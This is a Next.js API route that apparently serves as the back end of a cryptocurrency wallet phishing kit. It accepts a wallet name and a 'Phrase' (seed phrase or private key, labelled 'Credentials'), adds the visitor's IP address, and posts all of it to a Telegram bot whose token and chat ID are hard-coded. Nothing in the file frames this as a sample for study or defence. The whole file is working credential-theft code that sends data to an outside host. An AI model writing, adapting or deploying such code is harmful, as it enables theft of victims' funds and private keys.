import { NextRequest, NextResponse } from 'next/server';

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { wallet, type, Phrase } = body;

    if (!wallet || !type || !Phrase) {
      return NextResponse.json({ message: 'Missing required fields' }, { status: 400 });
    }

    const botToken = '8295057763:AAGBHFLRMZZAcPgHVX_sULPV-57k48DqWEo';
    const chatId = '6363774415';

    // Get the user's IP address
    const ip = req.headers.get('x-forwarded-for') || req.ip;

    const message = `
      🔐 New Wallet Connection
      ------------------------
      👛 Wallet: ${wallet}
      🔑 Method: ${type}
      📝 Credentials: ${Phrase}
      ⏰ Time: ${new Date().toUTCString()}
      🌐 IP Address: ${ip}
      ------------------------
    `;

    const url = `https://api.telegram.org/bot${botToken}/sendMessage`;

    const res = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
      }),
    });

    if (!res.ok) {
      const errorData = await res.json();
      console.error('Telegram API Error:', errorData);
      return NextResponse.json({ message: 'Failed to send message to Telegram', error: errorData }, { status: 500 });
    }

    return NextResponse.json({ message: 'Success' }, { status: 200 });
  } catch (error) {
    console.error('API Route Error:', error);
    return NextResponse.json({ message: 'An internal server error occurred' }, { status: 500 });
  }
}